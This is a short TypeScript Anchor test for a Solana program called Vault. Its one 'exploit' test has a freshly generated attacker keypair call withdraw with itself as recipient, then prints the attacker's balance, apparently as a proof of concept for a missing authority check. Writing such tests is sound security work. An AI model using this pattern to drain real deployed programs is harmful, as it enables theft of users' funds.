import * as anchor from "@coral-xyz/anchor";
import { BN, Program } from "@coral-xyz/anchor";
import { Connection, Keypair, PublicKey } from "@solana/web3.js";
import { assert } from "chai";
const provider = anchor.AnchorProvider.env();
const program = anchor.workspace.Vault as Program<any>;
const admin = Keypair.generate();
const attacker = Keypair.generate();
async function report(k: PublicKey) { console.log((await provider.connection.getBalance(k))); }
it("exploit", async () => {
  await program.methods.withdraw(new BN(1)).accounts({ recipient: attacker.publicKey }).signers([attacker]).rpc();
  await report(attacker.publicKey);
});
